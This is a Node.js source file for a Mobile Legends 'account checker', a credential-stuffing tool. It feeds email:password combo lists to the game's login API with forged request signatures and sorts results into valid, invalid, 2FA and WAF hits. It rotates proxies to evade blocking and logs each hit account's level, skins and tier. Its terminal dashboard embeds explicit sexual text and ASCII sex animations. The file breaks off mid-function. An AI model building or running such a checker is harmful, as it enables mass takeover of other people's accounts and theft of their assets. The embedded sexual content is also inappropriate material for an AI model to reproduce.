/* ============================================================================
 * upass.js — Mobile Legends account checker (single-file Node.js port)
 * Dependencies (Node >= 18, tested on Node 22):
 *   npm install undici puppeteer-core chrome-remote-interface tough-cookie
 * Run: node upass.js combo.txt --workers 3 --no-prompt
 * Substitutions vs Python original:
 *   - cloakbrowser.launch_async -> puppeteer-core launching an installed Chrome.
 *   - per-context proxy -> browser launched per-worker with --proxy-server
 *     when proxy rotation is enabled (puppeteer has no per-context proxy).
 *   - rich -> hand-rolled ANSI renderer (same panels + intimacy animation).
 *   - info.get_player_info / lookup_player_data (binary SDP protocol) ->
 *     HTTP postJson fallback (lookupPlayerData). [MISSING: info endpoint details]
 * ============================================================================
 */
const VERSION = "1.0.0";
'use strict';

const crypto = require('node:crypto');
const fs = require('node:fs');
const fsp = require('node:fs/promises');
const path = require('node:path');
const readline = require('node:readline');
const { request } = require('undici');
const puppeteer = require('puppeteer-core');
const { CookieJar } = require('tough-cookie');

// ============================================================================
//  CONSTANTS
// ============================================================================
const BASE = __dirname;
const OUTPUT_DIR_DEFAULT = path.join(BASE, 'output');
let OUTPUT_DIR = OUTPUT_DIR_DEFAULT;
const DEVICES_FILE = path.join(BASE, 'devices.txt');
let PROXY_FILE = path.join(BASE, 'proxies.txt');

const API_URL = process.env.MLBB_LOGIN_API || 'https://accountmtapi.mobilelegends.com/';
const LOGIN_PAGE = 'https://mtacc.mobilelegends.com/v3.0/inapp/loginbyemail';
const FETCH_HEADERS = {
  'Content-Type': 'application/json',
  Accept: 'application/json, text/plain, */*',
  'X-Requested-With': 'com.mobile.legends',
  Referer: LOGIN_PAGE,
  Origin: 'https://mtacc.mobilelegends.com',
};

const MAX_RETRIES = 2;
const RETRY_PAUSE = 0.25;
const INFO_FETCH_TIMEOUT = 15.0;
const DO_LOGIN_TIMEOUT = 45.0;
const PROXY_FAIL_ROTATE_THRESHOLD = 2;
const PROXY_RELOAD_INTERVAL = 30.0;
const PROXY_TEST_TIMEOUT = 15;
const PROXY_TEST_URL = LOGIN_PAGE;
const BROWSER_LAUNCH_RETRIES = 3;

let HEADLESS = true;
const MAX_CONTEXTS = 30;
let NUM_CONTEXTS = 3;
let BATCH_RESET_ACCOUNTS = 25;
let PROXY_ENABLED = false;
const DEBUG = false;

const TWOFA_CODES = new Set([1086, 1087, 1088, 1089, 1090]);

// ============================================================================
//  COLLECTION TIER
// ============================================================================
const COLLECTOR_TIERS = [
  'World', 'Mega', 'Exalted', 'Renowned',
  'Expert', 'Seasoned', 'Junior', 'Amateur',
];
const TIER_KEYS = [...COLLECTOR_TIERS, 'No Tier'];

const STATS = {
  checked: 0, valid: 0, invalid: 0, '2fa': 0, waf: 0,
  error: 0, waf_solved: 0, browser_resets: 0,
  proxies: 0, proxy_working: 0,
};
const COLLECTION_COUNTS = Object.fromEntries(TIER_KEYS.map((k) => [k, 0]));

function incStat(key, amount = 1) {
  STATS[key] = (STATS[key] || 0) + amount;
}
function incCollection(tierName) {
  if (tierName in COLLECTION_COUNTS) COLLECTION_COUNTS[tierName] += 1;
  else COLLECTION_COUNTS['No Tier'] += 1;
}
function getStatsSnapshot() { return { ...STATS }; }
function getCollectionSnapshot() { return { ...COLLECTION_COUNTS }; }

function tierNameFromLabel(collectorTier) {
  if (!collectorTier || collectorTier === 'No Tier' || collectorTier === 'Unknown') {
    return 'No Tier';
  }
  const first = String(collectorTier).split(' ')[0];
  return COLLECTOR_TIERS.includes(first) ? first : 'No Tier';
}

// ============================================================================
//  SIMPLE ASYNC PRIMITIVES (Mutex, Event, Queue)
// ============================================================================
class Mutex {
  constructor() { this._q = Promise.resolve(); }
  run(fn) {
    const p = this._q.then(() => fn());
    this._q = p.catch(() => {});
    return p;
  }
}

class AsyncEvent {
  constructor() { this._resolvers = []; this._isSet = false; }
  set() {
    if (this._isSet) return;
    this._isSet = true;
    const rs = this._resolvers.splice(0);
    for (const r of rs) r();
  }
  clear() { this._isSet = false; }
  async wait() {
    if (this._isSet) return;
    await new Promise((res) => this._resolvers.push(res));
  }
}

class AsyncQueue {
  constructor() { this._items = []; this._waiters = []; }
  put(item) {
    this._items.push(item);
    const w = this._waiters.shift();
    if (w) w();
  }
  putNowait(item) { this.put(item); }
  async get() {
    if (this._items.length) return this._items.shift();
    await new Promise((res) => this._waiters.push(res));
    return this._items.shift();
  }
  getNowait() {
    if (this._items.length) return this._items.shift();
    throw new Error('queue empty');
  }
  empty() { return this._items.length === 0; }
  taskDone() { /* no-op: join not used */ }
}

// Per-file write mutexes (matches _FILE_LOCK semantics).
const fileLocks = new Map();
function withFileLock(key, fn) {
  if (!fileLocks.has(key)) fileLocks.set(key, { queue: Promise.resolve() });
  const lk = fileLocks.get(key);
  const p = lk.queue.then(() => fn());
  lk.queue = p.catch(() => {});
  return p;
}

// ============================================================================
//  FINAL DASHBOARD — YOUR PYTHON FILES IS READY EDITION (ANSI renderer)
// ============================================================================
const READY_BANNER = [
  '██╗   ██╗ ██████╗ ██╗   ██╗██████╗     ██████╗ ██╗   ██╗████████╗██╗  ██╗ ██████╗ ███╗   ██╗',
  '╚██╗ ██╔╝██╔═══██╗██║   ██║██╔══██╗    ██╔══██╗╚██╗ ██╔╝╚══██╔══╝██║  ██║██╔═══██╗████╗  ██║',
  ' ╚████╔╝ ██║   ██║██║   ██║██████╔╝    ██████╔╝ ╚████╔╝    ██║   ███████║██║   ██║██╔██╗ ██║',
  '  ╚██╔╝  ██║   ██║██║   ██║██╔══██╗    ██╔═══╝   ╚██╔╝     ██║   ██╔══██║██║   ██║██║╚██╗██║',
  '   ██║   ╚██████╔╝╚██████╔╝██║  ██║    ██║        ██║      ██║   ██║  ██║╚██████╔╝██║ ╚████║',
  '   ╚═╝    ╚═════╝  ╚═════╝ ╚═╝  ╚═╝    ╚═╝        ╚═╝      ╚═╝   ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═══╝',
];

const INTERMITTENT_WORDS = [
  '~*~  s a r a p . . .   b b y   ~*~',
  '',
  '>>>   d o g g y s t y l e   . . .   f a s t   <<<',
  '   . . .   n a k a h i g a   . . .   ',
  '***   a h h h   s h i t t . . .   ***',
  '',
  '~*~   o h h h . . .   m m m m h h h   ~*~',
  '   . . .   d o n \' t   s t o p   . . .   ',
];

const WOMAN_MOODS = [
  'BABAE (DOGGY): "Ahhhh... shitt bby... ang bilis... sarap na sarap na ako!!"',
  'BABAE (DOGGY): "...ohhh bby... sige pa... bilisan... shitt..."',
  'BABAE (DOGGY): "Mmmmhhhh... ahh bby... sarap sobra... huwag kang hihinto!!"',
  'BABAE (NAKAHIGA): "Ahhhh... nakahiga na bby... mas malalim... sarap na sarap!!"',
  'BABAE (NAKAHIGA): "...ohhh shitt... sarap pag nakahiga bby... ahhhhhh..."',
  'BABAE (NAKAHIGA): "Bby... mmmmhhhh... sarap... ohhh... ahh... shitt!!"',
];

const INTIMACY_FRAMES = [
  [
    '   [ MODE: DOGGYSTYLE • STEADY ]        "aahhh... bilis bby... sarap na sarap!!"    ',
    '                (o‿o)🔥                       (♥‿♥)♥🔥♥                             ',
    '                /| |\\  ====>                  /| |\\                                ',
    '               / | | \\                       / | | \\                               ',
    '                 / \\                           / \\                                 ',
    '   "shitt ang sikip bby!!"                "ohhh ahh bby sarap sobra!!"              ',
  ],
  [
    '   [ MODE: DOGGYSTYLE • FAST ]          "...shitt bby... bilis..."                ',
    '                 (o_o)🔥♥                      (♥o♥)🔥🔥♥                            ',
    '                 /| |\\  ====>                  /| |\\                                ',
    '                / | | \\                       / | | \\                               ',
    '                 /   \\                         /   \\                                ',
    '   "...don\'t stop bby..."                 "...ahhhh ohhh bby..."                    ',
  ],
  [
    '   [ MODE: DOGGYSTYLE • PEAK ]          "mmmmhhhh ahh bby sarap na sarap!!"       ',
    '                (♥‿♥)🔥🔥                      (♥‿♥)♥🔥♥                             ',
    '                /| |\\  ====>                  /| |\\                                ',
    '               / | | \\                       / | | \\                               ',
    '                 / \\                           / \\                                 ',
    '   "faster bby, shitt!!"                  "ahhh shitt bby sarap sobra!!"             ',
  ],
  [
    '   [ MODE: NAKAHIGA • DEEP ]            "ahhh... nakahiga na bby... sarap!!"      ',
    '                       (o‿o)🔥                                                      ',
    '                       /| |\\                                                         ',
    '         ==============(♥‿♥)♥🔥♥==============                                      ',
    '         _____________________________________                                      ',
    '   "mas malalim bby, shitt!!"            "ohhh ahh bby sarap na sarap!!"            ',
  ],
  [
    '   [ MODE: NAKAHIGA • FAST ]            "...shitt bby... nakahiga..."             ',
    '                        (o_o)🔥🔥                                                    ',
    '                        /| |\\                                                        ',
    '         ===============(♥o♥)♥🔥♥==============                                      ',
    '         _____________________________________                                      ',
    '   "...sarap mo bby..."                   "...ahhhh ohhh..."                        ',
  ],
  [
    '   [ MODE: NAKAHIGA • PEAK ]            "mmmmhhhh sarap na sarap bby!!"           ',
    '                       (♥‿♥)🔥🔥♥                                                   ',
    '                       /| |\\                                                         ',
    '         ==============(♥‿♥)♥🔥♥==============                                      ',
    '         _____________________________________                                      ',
    '   "ohhh shitt bby..."                   "ahhh shitt bby sarap na sarap!!"           ',
  ],
];

const MOOD_FX = [
  '♥ 🔥 your python files is ready • DOGGYSTYLE • SARAP NA SARAP • AHHH BBY 🔥 ♥',
  '🔥 ♥ ...ahhh shitt bby... bilis pa bby... your python files is ready... ♥ 🔥',
  '♥ 🔥 your python files is ready • NAKAHIGA • MAS MALALIM • SARAP NA SARAP 🔥 ♥',
  '🔥 ♥ ...mmmmhhhh sarap... ohhh ahh bby... your python files is ready... ♥ 🔥',
];

const GROUND_FX = [
  '♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥',
  '♥♥   your python files is ready   ♥♥   ...sarap na sarap...   ♥♥   shitt bby   ♥♥',
  '♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥♥',
];

function fadePhrase(phrase, tick) {
  if (!phrase) return '';
  const mode = tick % 6;
  if (mode === 0 || mode === 2 || mode === 4) return phrase;
  if (mode === 1) {
    const words = phrase.split(/\s+/);
    if (words.length <= 2) return words.length ? `... ${words[0]} ...` : '';
    return words.map((w, i) => (i % 2 === 0 ? w : '...')).join(' ');
  }
  if (mode === 3) {
    const words = phrase.split(/\s+/);
    return words.filter((w, i) => (i + tick) % 3 === 0).join('  ');
  }
  return '   . . .   ';
}

const A = {
  reset: '\x1b[0m',
  bold: '\x1b[1m',
  dim: '\x1b[2m',
  red: '\x1b[31m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  blue: '\x1b[34m',
  magenta: '\x1b[35m',
  cyan: '\x1b[36m',
  white: '\x1b[37m',
  brightRed: '\x1b[91m',
  brightGreen: '\x1b[92m',
  brightYellow: '\x1b[93m',
  brightBlue: '\x1b[94m',
  brightMagenta: '\x1b[95m',
  brightCyan: '\x1b[96m',
  brightWhite: '\x1b[97m',
};
function paint(code, text) { return `${code}${text}${A.reset}`; }

class LiveDashboard {
  constructor(total) {
    this.total = total;
    this.startTime = Date.now();
    this.logQueue = [];
    this.recentHits = [];
    this.workerStatus = {};
    this._tick = 0;
  }

  setWorkerStatus(wid, status) { this.workerStatus[wid] = status; }

  addLog(msg, style) {
    const ts = new Date().toTimeString().slice(0, 8);
    const safe = String(msg).replace(/\[/g, '\\[');
    this.logQueue.unshift(`${paint(A.dim, `[${ts}]`)} ${paint(A.brightYellow, '➤')} ${safe}`);
    if (this.logQueue.length > 8) this.logQueue.length = 8;
  }

  addHit(email, roleId, level, skins, rank, tierVec) {
    const tv = tierVec || [0, 0, 0, 0, 0, 0];
    const line = `${paint(A.brightGreen, String(email))} | ID:${roleId} | Lv.${level} | Skins:${skins} | Tier:${tv.join(' ')} | ${rank}`;
    this.recentHits.unshift(line);
    if (this.recentHits.length > 8) this.recentHits.length = 8;
  }

  _renderIntimacy() {
    const phase = this._tick % INTIMACY_FRAMES.length;
    const sceneFrame = INTIMACY_FRAMES[phase];
    const fx = fadePhrase(MOOD_FX[this._tick % MOOD_FX.length], this._tick);
    const animWord = fadePhrase(INTERMITTENT_WORDS[this._tick % INTERMITTENT_WORDS.length], this._tick + 1);
    const womanMood = fadePhrase(WOMAN_MOODS[phase % WOMAN_MOODS.length], this._tick);
    const ground = GROUND_FX[this._tick % GROUND_FX.length];

    const wordColors = [A.brightRed, A.brightMagenta, A.brightYellow, A.brightCyan];
    const wCol = wordColors[this._tick % wordColors.length];
    const modeTag = phase < 3 ? 'DOGGYSTYLE' : 'NAKAHIGA';
    const subTag = fadePhrase(`${modeTag} • sarap na sarap • your python files is ready • shitt bby`, this._tick);

    const lines = [];
    lines.push(paint(wCol, animWord));
    lines.push(paint(A.bold + A.magenta, fx));

    const bannerColors = [A.bold + A.red, A.bold + A.magenta, A.bold + A.yellow, A.bold + A.magenta, A.bold + A.red, A.bold + A.white];
    READY_BANNER.forEach((bline, idx) => {
      const c = bannerColors[(idx + this._tick) % bannerColors.length];
      lines.push(paint(c, bline));
    });

    lines.push(paint(A.bold + A.brightYellow, womanMood));
    lines.push(paint(A.bold + A.cyan, `✦ ${subTag} ✦`));

    sceneFrame.forEach((sLine, idx) => {
      let rendered = sLine;
      let col = A.bold + A.white;
      if (idx === 0 || idx === sceneFrame.length - 1) {
        if (idx === sceneFrame.length - 1) rendered = fadePhrase(sLine, this._tick);
        col = A.bold + A.brightYellow;
      } else if (sLine.includes('♥') || sLine.includes('🔥')) {
        col = A.bold + A.brightRed;
      }
      lines.push(paint(col, rendered));
    });

    const leftLbl = fadePhrase('LALAKI (shitt bby)', this._tick);
    const midLbl = fadePhrase('♥ SARAP NA SARAP ♥', this._tick + 1);
    const rightLbl = fadePhrase('BABAE (ahhh sarap bby)', this._tick + 2);
    lines.push(
      paint(A.bold + A.red, `◄ ${leftLbl} ►`) + '   ' +
      paint(A.bold + A.magenta, midLbl) + '   ' +
      paint(A.bold + A.brightYellow, `◄ ${rightLbl} ►`)
    );
    lines.push(paint(A.bold + A.magenta, ground));
    lines.push(paint(wCol, animWord));
    return lines.join('\n');
  }

  render() {
    const snap = getStatsSnapshot();
    const checked = snap.checked, valid = snap.valid;
    const invalid = snap.invalid, tfa = snap['2fa'];
    const waf = snap.waf, err = snap.error;
    const proxies = snap.proxies, proxyOk = snap.proxy_working;

    const el = Math.max((Date.now() - this.startTime) / 1000, 0.001);
    const speed = checked / el;
    const remaining = Math.max(0, this.total - checked);
    const eta = speed > 0 ? remaining / speed : 0;
    const pct = this.total ? (checked / this.total * 100) : 100.0;

    this._tick += 1;
    const fx = fadePhrase(MOOD_FX[this._tick % MOOD_FX.length], this._tick);
    const animWord = fadePhrase(INTERMITTENT_WORDS[this._tick % INTERMITTENT_WORDS.length], this._tick);
    const tagline = fadePhrase('your python files is ready • sarap na sarap • shitt bby', this._tick + 1);
    const now = new Date().toTimeString().slice(0, 8);

    const header =
      paint(A.bold + A.brightMagenta, animWord) + '\n' +
      paint(A.bold + A.cyan, '● ACTIVE') + '   ' +
      paint(A.bold + A.white, `Workers ${NUM_CONTEXTS}`) + '               ' +
      paint(A.bold + A.yellow, tagline) + '   ' +
      paint(A.dim, now) + '   ' +
      paint(A.bold + A.magenta, fx);

    const statsLines =
      `${paint(A.cyan, 'Done      ')}${paint(A.white, `${checked.toLocaleString()} / ${this.total.toLocaleString()}`)}\n` +
      `${paint(A.cyan, 'Valid     ')}${paint(A.bold + A.green, valid.toLocaleString())}\n` +
      `${paint(A.cyan, '2FA       ')}${paint(A.bold + A.magenta, tfa.toLocaleString())}\n` +
      `${paint(A.cyan, 'Invalid   ')}${paint(A.bold + A.red, invalid.toLocaleString())}\n` +
      `${paint(A.cyan, 'Errors    ')}${paint(A.yellow, err.toLocaleString())}`;

    const workersLines =
      `${paint(A.cyan, 'Workers   ')}${paint(A.white, String(NUM_CONTEXTS))}\n` +
      `${paint(A.cyan, 'Queue     ')}${paint(A.white, remaining.toLocaleString())}\n` +
      `${paint(A.cyan, 'Speed     ')}${paint(A.white, `${speed.toFixed(1)} c/s`)}\n` +
      `${paint(A.cyan, 'Errors    ')}${paint(A.yellow, String(err))}\n` +
      `${paint(A.cyan, 'Proxies   ')}${paint(A.white, `${proxyOk}/${proxies}`)}`;

    const col = getCollectionSnapshot();
    const colLines = TIER_KEYS.map((name) =>
      `${paint(A.magenta, name.padEnd(9))} ${paint(A.bold + A.white, col[name].toLocaleString())}`
    ).join('\n');

    const barWidth = 30;
    const filled = Math.min(barWidth, Math.max(0, Math.floor(pct / 100 * barWidth)));
    const bar = paint(A.green, '█'.repeat(filled)) + paint(A.dim, '░'.repeat(barWidth - filled));
    const progressLine =
      `${paint(A.bold + A.white, 'Progress')}  ` +
      `${paint(A.bold + A.green, checked.toLocaleString())} / ${this.total.toLocaleString()}   ` +
      `${paint(A.white, bar)}  ${pct.toFixed(1)}%   ` +
      `Speed ${speed.toFixed(1)}/s   Elapsed ${String(Math.floor(el / 60)).padStart(2, '0')}:${String(Math.floor(el % 60)).padStart(2, '0')}   ` +
      `ETA ${String(Math.floor(eta / 60)).padStart(2, '0')}:${String(Math.floor(eta % 60)).padStart(2, '0')}`;

    const logText = this.logQueue.length ? this.logQueue.join('\n') : `${paint(A.dim, `${tagline}... waiting...`)}`;

    const intimacyText = this._renderIntimacy();

    const footer =
      `${paint(A.bold + A.brightYellow, animWord)}\n` +
      `${paint(A.green, '● running')}        ` +
      `${paint(A.dim, 'Q Quit   P Pause / Resume')}   ` +
      `${paint(A.bold + A.yellow, tagline)}   ` +
      `${paint(A.bold + A.magenta, fx)}`;

    const L = [];
    L.push(paint(A.bold + A.brightMagenta, '╔══════════════════════════════════════════════════════════════════════════════════════════════════════════════╗'));
    L.push(paint(A.bold + A.brightMagenta, '║') + ' ' + header + ' ' + paint(A.bold + A.brightMagenta, '║'));
    L.push(paint(A.bold + A.brightMagenta, '╚══════════════════════════════════════════════════════════════════════════════════════════════════════════════╝'));
    L.push('');
    L.push(paint(A.bold + A.white, '┌─ STATS ────────────────────────────────────────────┐'));
    statsLines.split('\n').forEach((ln) => L.push(`${paint(A.white, '│')} ${ln}`));
    L.push(paint(A.bold + A.white, '└─────────────────────────────────────────────────────┘'));
    L.push(paint(A.bold + A.white, '┌─ WORKERS ──────────────────────────────────────────┐'));
    workersLines.split('\n').forEach((ln) => L.push(`${paint(A.white, '│')} ${ln}`));
    L.push(paint(A.bold + A.white, '└─────────────────────────────────────────────────────┘'));
    L.push(paint(A.bold + A.white, '┌─ COLLECTION TIER ──────────────────────────────────┐'));
    colLines.split('\n').forEach((ln) => L.push(`${paint(A.white, '│')} ${ln}`));
    L.push(paint(A.bold + A.white, '└─────────────────────────────────────────────────────┘'));
    L.push('');
    L.push(paint(A.bold + A.white, '┌─ PROGRESS ──────────────────────────────────────────┐'));
    L.push(`${paint(A.white, '│')} ${progressLine}`);
    L.push(paint(A.bold + A.white, '└─────────────────────────────────────────────────────┘'));
    L.push(paint(A.bold + A.magenta, '┌─ ♥ ACTIVITY LOG • your python files is ready ♥ ───┐'));
    logText.split('\n').forEach((ln) => L.push(`${paint(A.white, '│')} ${ln}`));
    L.push(paint(A.bold + A.magenta, '└─────────────────────────────────────────────────────┘'));
    L.push(paint(A.bold + A.brightRed, '┌─ 🔥 your python files is ready • DOGGYSTYLE & NAKAHIGA 🔥 ─┐'));
    intimacyText.split('\n').forEach((ln) => L.push(`${paint(A.white, '│')} ${ln}`));
    L.push(paint(A.bold + A.brightRed, '└─────────────────────────────────────────────────────┘'));
    L.push('');
    L.push(paint(A.bold + A.brightMagenta, '╔══════════════════════════════════════════════════════════════════════════════════════════════════════════════╗'));
    L.push(paint(A.bold + A.brightMagenta, '║') + ' ' + footer + ' ' + paint(A.bold + A.brightMagenta, '║'));
    L.push(paint(A.bold + A.brightMagenta, '╚══════════════════════════════════════════════════════════════════════════════════════════════════════════════╝'));
    L.push(paint(A.reset, ''));
    return L.join('\n');
  }
}

// ============================================================================
//  CRYPTO HELPERS
// ============================================================================
function md5(t) {
  return crypto.createHash('md5').update(t, 'utf8').digest('hex').toLowerCase();
}

function wafSign(op, params) {
  const p = { ...params };
  p.country = '';
  const parts = Object.keys(p).sort()
    .filter((k) => p[k] !== null && k !== 'only_check' && k !== 'sms_type')
    .map((k) => `${k}=${p[k]}&`)
    .join('');
  return md5(parts + `op=${op}`);
}

function makePayload(email, password) {
  const p = { account: email, md5pwd: md5(password) };
  return JSON.stringify({
    op: 'new_login_pwd',
    sign: wafSign('new_login_pwd', p),
    params: { ...p, country: '' },
    lang: 'en',
  });
}

function dummyPayload() {
  return makePayload('waf_probe@example.com', '000000');
}

function is2faResponse(code, msg, data, rawDict) {
  let codeInt = null;
  try { codeInt = code !== null && code !== undefined ? parseInt(code, 10) : null; } catch (e) { codeInt = null; }
  if (codeInt !== null && TWOFA_CODES.has(codeInt)) return true;
  const low = (msg || '').toLowerCase();
  const compact = low.replace(/ /g, '').replace(/_/g, '');
  if (
    compact.includes('needemailcode') ||
    (low.includes('email') && (low.includes('code') || low.includes('verif'))) ||
    data.need_email_code === true ||
    rawDict.need_email_code === true
  ) return true;
  return false;
}

// ============================================================================
//  CLASSIFIER
// ============================================================================
function classify(text) {
  if (!text) return { status: 'waf', data: { message: 'empty_response' } };
  const stripped = text.trim();
  if (!stripped.startsWith('{')) {
    const low = stripped.toLowerCase();
    if (low.includes('aliyuncaptcha') || low.includes('slider') || low.includes('verify')) {
      return { status: 'waf', data: { message: 'waf_html_slider' } };
    }
    return { status: 'waf', data: { message: `waf_html_${stripped.length}b` } };
  }
  let data;
  try { data = JSON.parse(stripped); } catch (e) { return { status: 'waf', data: { message: 'json_parse_fail' } }; }
  if (typeof data !== 'object' || data === null || Array.isArray(data)) {
    return { status: 'error', data: { message: 'non_dict_json' } };
  }

  const code = data.code !== undefined ? data.code : -999;
  const msg = String(data.message || data.msg || '').trim();
  const lowMsg = msg.toLowerCase();
  const inner = (data.data && typeof data.data === 'object' && !Array.isArray(data.data)) ? data.data : {};

  if (code === 0 || String(code) === '0') {
    const guid = String(inner.guid || data.guid || '').trim();
    const sess = String(inner.session || data.session || '').trim();
    if (guid || sess) {
      const out = { ...inner };
      if (!out.guid) out.guid = guid;
      if (!out.session) out.session = sess;
      const roleId = data.app_role_id || inner.app_role_id ||
        ((inner.role && typeof inner.role === 'object') ? inner.role.app_role_id : undefined);
      if (roleId && !out.app_role_id) out.app_role_id = String(roleId);
      return { status: 'valid', data: out };
    }
    if (is2faResponse(code, msg, inner, data)) {
      const out = { ...data };
      if (guid && !out.guid) out.guid = guid;
      return { status: '2fa', data: out };
    }
    return { status: 'error', data: { message: msg || 'code_0_missing_session' } };
  }

  if (is2faResponse(code, msg, inner, data)) {
    const out = { ...data };
    const guid = String(inner.guid || data.guid || '').trim();
    if (guid && !out.guid) out.guid = guid;
    return { status: '2fa', data: out };
  }

  let codeNum = -999;
  try { codeNum = parseInt(code, 10); } catch (e) { codeNum = -999; }

  if (codeNum === 1005 || codeNum === 3301 || codeNum === 3302) {
    return { status: 'invalid', data };
  }
  if (codeNum === 1013 || codeNum === -2 || codeNum === -1 ||
      lowMsg.includes('captcha') || lowMsg.includes('waf') || lowMsg.includes('freq')) {
    return { status: 'waf', data };
  }
  return { status: 'error', data: { message: `${msg || 'unknown'} (code=${code})` } };
}

// ============================================================================
//  PROXY UTILITIES
// ============================================================================
function parseProxy(raw) {
  try {
    raw = String(raw || '').trim();
    if (!raw || raw.startsWith('#')) return null;
    if (raw.includes('\t')) raw = raw.replace(/\t/g, ':');
    if (raw.includes('://')) {
      const m2 = raw.match(/^([a-zA-Z][a-zA-Z0-9+.-]*):\/\/([^/?#]*)/);
      if (!m2) return null;
      const scheme = m2[1].toLowerCase();
      if (!['http', 'https', 'socks5', 'socks5h'].includes(scheme)) return null;
      const authority = m2[2];
      let userinfo = '';
      let hostport = authority;
      const atIdx = authority.lastIndexOf('@');
      if (atIdx >= 0) { userinfo = authority.slice(0, atIdx); hostport = authority.slice(atIdx + 1); }
      let host = hostport;
      let port = null;
      if (hostport.startsWith('[')) {
        const close = hostport.indexOf(']');
        if (close >= 0) {
          host = hostport.slice(0, close + 1);
          const rest = hostport.slice(close + 1);
          if (rest.startsWith(':')) {
            const pNum = parseInt(rest.slice(1), 10);
            if (!isNaN(pNum)) port = pNum;
          }
        }
      } else {
        const hIdx = hostport.lastIndexOf(':');
        if (hIdx >= 0) {
          host = hostport.slice(0, hIdx);
          const pNum = parseInt(hostport.slice(hIdx + 1), 10);
          if (!isNaN(pNum)) port = pNum;
        }
      }
      if (!host || !port || !(port >= 1 && port <= 65535)) return null;
      const proxy = { server: `${scheme}://${host}:${port}` };
      if (userinfo) {
        const ui = userinfo.split(':');
        if (ui[0]) proxy.username = decodeURIComponent(ui[0]);
        if (ui.length > 1) proxy.password = decodeURIComponent(ui.slice(1).join(':'));
      }
      return proxy;
    }
    if (raw.includes('@')) {
      const idx = raw.lastIndexOf('@');
      const creds = raw.slice(0, idx);
      const hostpart = raw.slice(idx + 1);
      const credSplit = creds.split(':');
      const user = credSplit[0] || '';
      const pwd = credSplit.length > 1 ? credSplit.slice(1).join(':') : '';
      const hp = hostpart.split(':');
      if (hp.length !== 2) return null;
      const host = hp[0];
      const port = parseInt(hp[1], 10);
      if (!host || !(port >= 1 && port <= 65535)) return null;
      const proxy = { server: `http://${host}:${port}` };
      if (user) proxy.username = user;
      if (pwd) proxy.password = pwd;
      return proxy;
    }
    const parts = raw.split(':');
    if (parts.length === 2) {
      const host = parts[0];
      const port = parseInt(parts[1], 10);
      if (host && port >= 1 && port <= 65535) return { server: `http://${host}:${port}` };
    } else if (parts.length === 3) {
      const host = parts[0];
      const port = parseInt(parts[1], 10);
      const user = parts[2];
      if (host && port >= 1 && port <= 65535) {
        return { server: `http://${host}:${port}`, username: user };
      }
    } else if (parts.length === 4) {
      const portA = parseInt(parts[1], 10);
      if (parts[0] && portA >= 1 && portA <= 65535) {
        return { server: `http://${parts[0]}:${portA}`, username: parts[2], password: parts[3] };
      }
      const portB = parseInt(parts[3], 10);
      if (parts[2] && portB >= 1 && portB <= 65535) {
        return { server: `http://${parts[2]}:${portB}`, username: parts[0], password: parts[1] };
      }
    }
    return null;
  } catch (e) {
    return null;
  }
}

function safeProxyStr(proxy) {
  if (!proxy) return '<direct>';
  const server = proxy.server || '';
  const user = proxy.username || '';
  if (user) {
    if (server.includes('://')) {
      const idx = server.indexOf('://');
      const scheme = server.slice(0, idx);
      const rest = server.slice(idx + 3);
      return `${scheme}://${user}:***@${rest}`;
    }
    return `${user}:***@${server}`;
  }
  return server;
}

function loadProxies(filePath) {
  if (!fs.existsSync(filePath)) return [];
  const lines = [];
  const seen = new Set();
  try {
    const content = fs.readFileSync(filePath, 'utf8');
    for (const rawLn of content.split('\n')) {
      const ln = rawLn.replace(/^\uFEFF/, '').trim();
      if (ln && !ln.startsWith('#') && !seen.has(ln)) {
        seen.add(ln);
        lines.push(ln);
      }
    }
  } catch (e) { return []; }
  return lines;
}

async function testProxy(proxy, browser) {
  let ctx = null;
  try {
    ctx = await browser.createBrowserContext();
    const page = await ctx.newPage();
    page.setDefaultTimeout(PROXY_TEST_TIMEOUT * 1000);
    const resp = await page.goto(PROXY_TEST_URL, { waitUntil: 'domcontentloaded', timeout: PROXY_TEST_TIMEOUT * 1000 });
    return resp !== null && resp.status() < 502;
  } catch (e) {
    return false;
  } finally {
    await safeClose(ctx);
  }
}

async function testProxies(rawProxies, browser, concurrency = 8) {
  const sem = Math.max(1, concurrency);
  const good = [];
  const queue = [...rawProxies];
  const workers = [];
  const runOne = async () => {
    while (queue.length) {
      const raw = queue.shift();
      const proxy = parseProxy(raw);
      if (proxy && await testProxy(proxy, browser)) {
        good.push([raw, proxy]);
      }
    }
  };
  const n = Math.min(sem, rawProxies.length);
  for (let i = 0; i < n; i++) workers.push(runOne());
  await Promise.all(workers);
  return good;
}

class ProxyRotator {
  constructor(proxies, proxyFile = null) {
    this._proxyFile = proxyFile;
    this._lastReload = Date.now();
    this._proxies = [...(proxies || [])];
    this._idx = 0;
    this._bad = new Set();
  }

  _reloadFromDiskLocked(force = false) {
    if (!this._proxyFile || !fs.existsSync(this._proxyFile)) return;
    const now = Date.now();
    if (!force && (now - this._lastReload) < PROXY_RELOAD_INTERVAL * 1000) return;
    this._lastReload = now;
    const fresh = [];
    const seenKeys = new Set();
    try {
      const content = fs.readFileSync(this._proxyFile, 'utf8');
      for (const rawLn of content.split('\n')) {
        const ln = rawLn.replace(/^\uFEFF/, '').trim();
        if (!ln || ln.startsWith('#')) continue;
        const parsed = parseProxy(ln);
        if (parsed) {
          const key = safeProxyStr(parsed);
          if (!seenKeys.has(key)) {
            seenKeys.add(key);
            fresh.push(parsed);
          }
        }
      }
      if (fresh.length) {
        this._proxies = fresh;
        this._bad = new Set([...this._bad].filter((k) => seenKeys.has(k)));
      }
    } catch (e) { /* ignore */ }
  }

  nextProxy(current) {
    this._reloadFromDiskLocked(false);
    if (!this._proxies.length) return null;
    let alive = this._proxies.filter((p) => !this._bad.has(safeProxyStr(p)));
    if (!alive.length) {
      this._bad.clear();
      this._reloadFromDiskLocked(true);
      alive = [...this._proxies];
    }
    if (alive.length > 1 && current !== null && current !== undefined) {
      const curKey = safeProxyStr(current);
